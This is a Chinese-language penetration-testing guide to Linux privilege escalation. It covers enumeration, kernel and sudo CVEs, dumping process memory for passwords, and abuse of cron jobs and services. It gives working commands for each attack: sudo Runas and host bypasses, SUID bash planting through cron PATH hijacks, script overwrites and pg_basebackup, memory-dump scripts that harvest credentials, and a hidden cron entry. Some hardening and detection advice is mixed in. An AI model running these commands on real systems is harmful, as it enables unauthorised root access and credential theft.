# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Linux 权限提升

{{#include ../../../banners/hacktricks-training.md}}

如需更全面的背景信息和历史枚举流程，请参阅参考资料中列出的 g0tmi1k、Payatu、SANS、LPE Workshop、Linux-Privilege-Escalation 和 linux-private-i 资源。<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>系统信息

### <span class="translation-source-anchor" id="os-info"></span>操作系统信息

我们先来了解一下正在运行的操作系统

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### 路径

如果你**对 `PATH` 变量中的任意文件夹**具有写入权限，或许就能劫持某些库或二进制文件：

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>环境信息

环境变量中是否有有用的信息、密码或 API 密钥？

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>内核漏洞利用

检查内核版本，看看是否存在可用于提升权限的漏洞利用程序

[内核/LPE/CVE 部分](../../main-system-information/kernel-lpe-cves/README.md)汇总了本地权限提升案例，并链接到 Binary Exploitation 中更深入的 Linux 内核文章。测试案例前，请确认受影响的构建版本和配置。

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

你可以在这里找到一份不错的易受攻击内核列表，以及一些已经**编译好的漏洞利用程序**：[https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits)，以及[exploitdb 漏洞利用程序](https://gitlab.com/exploit-database/exploitdb-bin-sploits)。<sup>[[12]](#references)</sup>\
其他可以找到一些**编译好的漏洞利用程序**的网站：[https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries)， [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

要从该网站提取所有存在漏洞的内核版本，可以这样做：

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

以下工具可用于搜索内核漏洞利用程序：

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)（在受害机器上运行，仅检查适用于内核 2.x 的漏洞利用程序）

务必**在 Google 上搜索内核版本**；也许某个内核漏洞利用程序中提到了你的内核版本，这样你就能确认该漏洞利用程序是否适用。

其他内核漏洞利用技术：

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### <span class="translation-source-anchor" id="cve-2016-5195-dirtycow"></span>CVE-2016-5195（DirtyCow）

Linux 权限提升 - Linux 内核 <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Sudo 版本

根据以下内容中出现的易受攻击的 sudo 版本：

```bash
searchsploit sudo
```

可以使用此 grep 命令检查 sudo 版本是否存在漏洞。

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

上游 sudo **1.9.14 至 1.9.17** 存在漏洞：未提权的本地用户可通过 `--chroot` 选项提升为 root，条件是 sudo 从用户可控的目录加载 `/etc/nsswitch.conf`；上游已在 **1.9.17p1** 中修复此问题。检查相关路径中的所有 root 所有者且设置了 setuid 的可执行 sudo 二进制文件，因为 `sudo -V` 只会报告由 `PATH` 选中的二进制文件。发行版软件包可能已向旧版本回移植修复，但上游版本字符串未变，因此也要核实供应商软件包的状态。参见 [sudo 维护者的安全公告](https://www.openwall.com/lists/oss-security/2025/06/30/3)。<sup>[[28]](#references)[[29]](#references)</sup>

以下是用于利用该[漏洞](https://nvd.nist.gov/vuln/detail/CVE-2025-32463)的 [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot)。运行利用程序前，请确认你的 `sudo` 版本存在漏洞，并且支持 `chroot` 功能。  

更多信息请参阅原始[漏洞安全公告](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/)。<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>绕过 Sudo 基于主机的规则（CVE-2025-32462）

上游 sudo **1.8.8 至 1.9.17** 在评估基于主机的 sudoers 规则时，可能会使用 `sudo -h <host>` 提供的**主机名**，而不是**真实主机名**；上游已在 **1.9.17p1** 中修复此问题。用户仍必须在所选主机上拥有匹配的 sudoers 条目。还要检查供应商回移植的修复、其他 sudo 二进制文件以及本地策略。参见 [sudo 维护者的安全公告](https://www.openwall.com/lists/oss-security/2025/06/30/2)。<sup>[[29]](#references)</sup>

Requirements:
- 易受攻击的 sudo 版本
- 特定主机的 sudoers 规则（主机既不是当前主机名，也不是 `ALL`）

sudoers 规则示例：

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

通过伪造获准的主机名进行利用：

```bash
sudo -h devbox id
sudo -h devbox -i
```

如果解析所选名称时出现阻塞，请核实该名称在主机上的解析方式。日志或配置文件中出现某个名称，并不意味着它一定能够解析；而修改 `/etc/hosts` 通常需要特权写入权限。

#### sudo < v1.8.28

此[上游 Runas UID 绕过漏洞](https://ubuntu.com/security/CVE-2019-14287)需要存在一条有效的 sudo 规则，允许以除 root 外的`ALL`用户身份运行命令，例如 `(ALL, !root) /bin/bash`。调用者还必须获准使用该规则，包括满足任何身份验证要求。请查看已安装软件包的安全公告：供应商已将修复回移植到一些版本中，即使这些版本显示的上游版本号仍低于 1.8.28。仅有 `!root` 规则或旧版本，并不能确认系统存在风险。被动枚举期间不要测试特权命令。

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>Dmesg 签名验证失败

查看 HTB 的 **smasher2 靶机**，了解如何利用此漏洞的**示例**

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>更多系统枚举

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>枚举可能的防御机制

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>容器逃逸

如果你位于容器内，请先查看以下容器安全部分，然后转到特定运行时的滥用方法页面：


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>驱动器

检查**哪些内容已挂载或卸载**，以及挂载位置和原因。如果有内容已卸载，可以尝试挂载它并检查其中是否有私人信息

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>有用的软件

枚举有用的二进制文件

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

另外，检查是否**安装了任何编译器**。如果你需要使用某种内核漏洞利用程序，这会很有用，因为建议在要使用它的机器上（或在类似机器上）进行编译

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>已安装的易受攻击软件

检查**已安装软件包和服务的版本**。例如，可能存在可用于提升权限的旧版 Nagios……\
建议手动检查较可疑已安装软件的版本。

```bash
dpkg -l #Debian
rpm -qa #Centos
```

如果你可以通过 SSH 访问该机器，也可以使用 **openVAS** 检查机器上是否安装了过时且易受攻击的软件。

> [!NOTE] > _请注意，这些命令会显示大量信息，其中大部分都没有用。因此，建议使用 OpenVAS 或类似应用程序来检查已安装软件的版本是否容易受到已知漏洞利用的攻击_

## <span class="translation-source-anchor" id="processes"></span>进程

查看正在运行的**进程**，并检查是否有进程拥有**超出应有范围的权限**（例如，由 root 运行的 Tomcat？）

```bash
ps aux
ps -ef
top -n 1
```

务必检查是否有[正在运行的 **electron/cef/chromium 调试器**，你可以利用它来提升权限](../../software-information/electron-cef-chromium-debugger-abuse.md)。**Linpeas** 会通过检查进程命令行中的 `--inspect` 参数来检测这些调试器。\
还要**检查你对进程二进制文件的权限**，也许你可以覆盖别人的文件。

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>跨用户父子进程链

子进程与父进程以**不同用户**身份运行并不一定意味着恶意，但这是一个有用的**排查信号**。有些用户身份切换是预期行为（`root` 启动服务用户进程、登录管理器创建会话进程），但异常的进程链可能暴露包装程序、调试辅助工具、持久化机制或薄弱的运行时信任边界。

快速检查：

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

如果发现可疑的进程链，请检查父进程的命令行，以及所有会影响其行为的文件（`config`、`EnvironmentFile`、辅助脚本、工作目录、可写参数）。在一些真实的提权路径中，子进程本身不可写，但**由父进程控制的配置**或辅助程序链却可以写入。

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>已删除的可执行文件和已删除但仍打开的文件

运行时文件通常在**删除后**仍可访问。这对于提权很有帮助，也可以从仍打开敏感文件的进程中恢复证据。

检查已删除的可执行文件：

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

如果 `/proc/<PID>/exe` 指向 `(deleted)`，则该进程仍在内存中运行旧的二进制映像。这是值得调查的重要信号，因为：

- 被移除的可执行文件可能包含有价值的字符串或凭据
- 运行中的进程可能仍会暴露有用的文件描述符
- 已删除的特权二进制文件可能表明近期发生过篡改或有人试图清理痕迹

全局收集已删除但仍打开的文件：

```bash
lsof +L1
```

如果发现有价值的文件描述符，可以直接恢复文件：

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

如果某个进程仍打开着已删除的机密文件、脚本、数据库导出文件或标志文件，这种方法尤其有用。

### <span class="translation-source-anchor" id="process-monitoring"></span>进程监控

你可以使用 [**pspy**](https://github.com/DominicBreuker/pspy) 等工具监控进程。这对于识别频繁执行的易受攻击进程，或在满足一组条件时执行的进程，非常有用。

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>在 sudo 下使用 Linux ProcMon

[适用于 Linux 的 ProcMon](https://github.com/microsoft/ProcMon-for-Linux) 可以跟踪指定进程和系统调用，并将跟踪记录保存为 SQLite 数据库。如果 `sudo -l` 允许不受限制地以 root 权限运行 `procmon` 命令，请考虑它是否能观察其他用户进程的输入或输出。此权限只是进一步审查的线索：跟踪器支持情况、实际生效的策略，以及是否存在合适的活动进程，都很重要。跟踪文件可能包含机密信息，因此请谨慎检查获准导出的内容，并避免收集无关进程的信息。

### <span class="translation-source-anchor" id="process-memory"></span>进程内存

服务器的某些服务会将**凭据以明文形式保存在内存中**。\
通常，你需要拥有**root 权限**才能读取属于其他用户的进程内存，因此，只有在你已经是 root 并想进一步查找凭据时，这样做通常才更有用。\
不过请记住，**普通用户可以读取自己拥有的进程的内存**。

> [!WARNING]
> 请注意，如今大多数机器**默认不允许使用 ptrace**，这意味着你无法转储属于你的非特权用户的其他进程。
>
> 文件 _**/proc/sys/kernel/yama/ptrace_scope**_ 控制 ptrace 的可访问性：
>
> - **kernel.yama.ptrace_scope = 0**：只要 UID 相同，所有进程都可以被调试。这是 ptrace 的经典工作方式。
> - **kernel.yama.ptrace_scope = 1**：只能调试父进程。
> - **kernel.yama.ptrace_scope = 2**：只有管理员可以使用 ptrace，因为这需要 CAP_SYS_PTRACE 能力。
> - **kernel.yama.ptrace_scope = 3**：任何进程都不能使用 ptrace 进行跟踪。设置此值后，需要重启才能再次启用 ptrace。

短暂解锁密码库的同 UID 进程，可能构成独立的凭据边界。允许跟踪时，正在运行且可转储的进程可能会通过输入系统调用或内存暴露密码库密码，即使加密的密码库文件本身仍受到保护。`ptrace_scope=0`只是一个前提条件：凭据匹配、目标进程是否可转储、其他 Linux 安全模块以及进程的生命周期也很重要。要将密码库条目用于 Unix root 登录，还需要单独检查凭据是否被重复使用。常规枚举应报告策略以及候选进程或密码库路径，而不应捕获输入或打印机密信息。参阅[内核的 Yama 文档](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html)和[ptrace 访问检查](https://man7.org/linux/man-pages/man2/ptrace.2.html)。

#### GDB

例如，如果你能够访问 FTP 服务的内存，就可以获取堆内存并在其中搜索凭据。

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>GDB 脚本

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps 和 /proc/$pid/mem

对于给定的进程 ID，**maps 会显示该进程虚拟地址空间中的内存映射方式**；它还会显示每个映射区域的**权限**。**mem** 伪文件**会暴露进程内存本身**。通过 **maps** 文件，我们可以了解哪些**内存区域可读**以及它们的偏移量。我们利用这些信息**定位到 mem 文件中的相应位置，并将所有可读区域转储**到文件中。

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` 提供对系统**物理**内存的访问，而非虚拟内存。可以使用 /dev/kmem 访问内核的虚拟地址空间。\
通常，`/dev/mem` 只有 **root** 和 **kmem** 组成员可以读取。

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>适用于 Linux 的 ProcDump

ProcDump 是经典 ProcDump 工具的 Linux 版重新实现，该工具原属 Windows 的 Sysinternals 工具套件。可在 [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux) 获取。

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>工具

要转储进程内存，可以使用：

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump)（root）- \_你可以手动移除对 root 权限的要求，并转储由你拥有的进程
- [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) 中的脚本 A.5（需要 root 权限）

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>从进程内存中获取凭据

#### <span class="translation-source-anchor" id="manual-example"></span>手动示例

如果发现身份验证器进程正在运行：

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

你可以转储该进程（参见前面的章节，了解转储进程内存的不同方法），然后在内存中搜索凭据：

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

工具 [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) 将**从内存中窃取明文凭据**，并从一些**常见文件**中窃取凭据。该工具需要 root 权限才能正常运行。

| 功能                                           | 进程名称         |
| ------------------------------------------------- | -------------------- |
| GDM 密码（Kali 桌面版、Debian 桌面版）       | gdm-password         |
| Gnome 钥匙环（Ubuntu 桌面版、ArchLinux 桌面版） | gnome-keyring-daemon |
| LightDM（Ubuntu 桌面版）                          | lightdm              |
| VSFTPd（活动 FTP 连接）                   | vsftpd               |
| Apache2（活动的 HTTP Basic Auth 会话）         | apache2              |
| OpenSSH（活动的 SSH 会话 - Sudo 使用情况）        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>搜索正则表达式/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>计划任务/Cron 作业

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Crontab UI（alseambusher）以 root 身份运行 – 基于 Web 的计划任务提权

如果 Web「Crontab UI」面板（alseambusher/crontab-ui）以 root 身份运行，且仅绑定到 loopback，仍可通过 SSH 本地端口转发访问它，并创建一个特权作业来提升权限。<sup>[[1]](#references)[[4]](#references)</sup>

典型利用链
- 通过 `ss -ntlp` / `curl -v localhost:8000` 查找仅监听 loopback 的端口（例如 127.0.0.1:8000）和 Basic-Auth realm
- 在运维文件中查找凭据：
  - 备份/脚本中包含 `zip -P <password>`
  - systemd 单元中公开了 `Environment="BASIC_AUTH_USER=..."`、`Environment="BASIC_AUTH_PWD=..."`
- 建立隧道并登录：
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- 创建一个高权限作业并立即运行（生成 SUID shell）：
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- 使用方法：
```bash
/tmp/rootshell -p   # root shell
```

加固
- 不要以 root 身份运行 Crontab UI；应使用专用用户并限制其权限
- 绑定到 localhost，并通过防火墙/VPN 进一步限制访问；不要重复使用密码
- 避免在单元文件中嵌入机密；使用机密存储或仅 root 可读的 EnvironmentFile
- 为按需执行的作业启用审计/日志记录

检查是否有计划任务存在漏洞。也许你可以利用由 root 执行的脚本（通配符漏洞？能否修改 root 使用的文件？使用符号链接？在 root 使用的目录中创建特定文件？）。

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

如果使用了 `run-parts`，请检查哪些名称会实际执行：

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

这可以避免误报。只有当你的有效载荷文件名符合本地 `run-parts` 规则时，可写的定期任务目录才有用。

### <span class="translation-source-anchor" id="cron-path"></span>Cron 路径

例如，在 _/etc/crontab_ 中可以找到 PATH：_PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

（_注意，用户“user”对 /home/user 具有写入权限_）

如果在此 crontab 中，root 用户尝试执行某个命令或脚本，却没有设置路径。例如：_\* \* \* \* root overwrite.sh_\
那么，你可以通过以下方式获取 root shell：

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron 使用含通配符的脚本（通配符注入）

如果某个由 root 执行的脚本在命令中包含“\*”，你就可以利用这一点造成意外后果（例如提权）。示例：

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**如果通配符前面带有类似** _**/some/path/\***_ **，则不会受到影响（即使** _./\*_ **也不会）。**

阅读以下页面，了解更多利用通配符的技巧：


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Cron 日志解析器中的 Bash 算术展开注入

Bash 算术可以将不可信文本解析为表达式。在受影响的 Bash 环境中，该表达式中的数组下标可能会执行命令替换。如果特权 cron/解析器将攻击者控制的日志文本放入此类算术比较中，命令替换就可能以解析器的身份运行。<sup>[[22]](#references)</sup>这取决于具体的 Bash 表达式和版本；展开变量中的裸 `$(...)0` 字符串本身并不能可靠地证明会发生重新求值。

输入也可能来自文件元数据，或从用户可写位置读取的其他字段。例如，读取图像 `Producer` 标签并将其与 `[[ "$producer" -eq "expected" ]]` 比较的特权清理脚本，执行的是算术比较，即使变量带有引号也是如此。追踪计划任务所用的身份、哪些文件可以提供该标签、比较前进行的任何转换，以及 Bash 的确切行为。对于文本标签，请使用字符串比较；对于数字，请先验证输入为十进制数字，再进行算术运算。参见 [Bash 算术规则](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html)。

- 典型的易受攻击模式：
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- 用于探测数组下标机制的安全本地行为测试（不涉及特权进程或文件更改）：
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

追踪实际的计划任务脚本，以及它打开的确切输入路径。即使日志文件本身不可写，能够写入其非 sticky 父目录并遍历该目录的用户，仍可能替换其中的目录项；`namei -l` 可帮助区分这些权限。使用其他可写日志路径、无法读取计划任务配置，或解析器从未将该字段作为 Bash 算术求值，都不足以证明存在这条攻击路径。

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Cron 脚本覆盖与符号链接

如果你**可以修改由 root 执行的 cron 脚本**，就能非常轻松地获取一个 shell：

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

如果由 root 执行的脚本使用了一个**你拥有完全访问权限的目录**，删除该文件夹并**创建一个指向其他目录的符号链接**或许会有用，让它指向由你控制的脚本所在目录

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>符号链接验证与更安全的文件处理

检查会按路径读取或写入文件的特权脚本/二进制文件时，请确认它们如何处理链接：

- `stat()`会跟随符号链接，并返回目标的元数据。
- `lstat()`会返回链接本身的元数据。
- `readlink -f`和`namei -l`有助于解析最终目标，并显示路径中每个组成部分的权限。

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

对于防御人员/开发者，防范符号链接伎俩的更安全做法包括：

- 使用`O_EXCL`搭配`O_CREAT`：如果路径已存在则失败（阻止攻击者预先创建链接/文件）。
- `openat()`：相对于可信目录文件描述符执行操作。
- `mkstemp()`：以原子方式创建权限安全的临时文件。

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>带有可写载荷的自定义签名 cron 二进制文件
如果普通用户能够写入 root cron 任务实际运行的二进制文件，就可能越过权限边界；但自定义签名检查可以拒绝未签名的替换文件。在有记录的案例中，root 所有的 ELF 文件权限为`0760`，这使其所属组成员能够写入该文件，而 root 所有者则可以执行它。可见的进程跟踪显示，任务运行该二进制文件前，`objcopy`先提取了`.text_sig`；完整的验证脚本无法读取。<sup>[[2]](#references)</sup>

成功的替换文件使用泄露的私钥签名材料，通过 ELF 签名工具进行了签名。其[格式文档](https://github.com/NUAA-WatchDog/linux-elf-binary-signer)说明，签名区段源自可执行文件的`.text`。仅仅向`.text_sig`添加证书或匹配字符串，并不能证明足以通过不可见的验证器检查。在断定可写的已签名二进制文件可被利用之前，请检查实际的计划任务路径、有效写入权限、root 调用方式以及验证器策略。仅有`.text_sig`区段，只能作为审查线索。

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>高频 cron 任务

你可以监控进程，查找每 1、2 或 5 分钟执行一次的进程。或许你可以借此提升权限。

例如，要**在 1 分钟内每 0.1 秒监控一次**，**按执行次数从少到多排序**，并删除执行次数最多的命令，可以这样做：

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**你也可以使用** [**pspy**](https://github.com/DominicBreuker/pspy/releases)（它会监控并列出每个启动的进程）。

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>保留攻击者设置的模式位的 root 备份（pg_basebackup）

如果由 root 所有的 cron 任务对你可写的数据库目录执行 `pg_basebackup`（或任何递归复制），你就可以植入一个 **SUID/SGID 二进制文件**，它会以相同的模式位重新复制到备份输出中，所有者和所属组均为 **root:root**。<sup>[[26]](#references)</sup>

典型的发现流程（作为低权限数据库用户）：
- 使用 `pspy` 找出每分钟调用类似 `/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` 命令的 root cron 任务。
- 确认源集群（例如 `/var/lib/postgresql/14/main`）对你可写，并且任务执行后目标目录（`/opt/backups/current`）的所有者变为 root。

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

这是因为 `pg_basebackup` 在复制集群时会保留文件模式位；由 root 调用时，目标文件会继承**root 所有权以及攻击者指定的 SUID/SGID**。任何类似的特权备份/复制程序，只要保留权限并写入可执行位置，就存在漏洞。

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>隐形 cron 任务

可以创建一个 cron 任务，在注释后**添加回车符**（不带换行符），这样 cron 任务仍会正常运行。示例（注意回车符）：

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

要检测这种隐蔽条目，请使用能够显示控制字符的工具检查 cron 文件：

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>服务

### <span class="translation-source-anchor" id="writable-service-files"></span>可写的 _.service_ 文件

检查你是否能写入任何 `.service` 文件，如果可以，你**可以修改它**，使其**执行**你的**后门，并在**服务**启动**时， **重启**或**停止**时执行（可能需要等到机器重启）。\
例如，在 .service 文件中加入 **`ExecStart=/tmp/script.sh`**，以此创建后门

### <span class="translation-source-anchor" id="writable-service-binaries"></span>可写的服务二进制文件

请记住，如果你对**服务执行的二进制文件拥有写权限**，就可以将其替换为后门；服务重新执行时，后门也会随之运行。

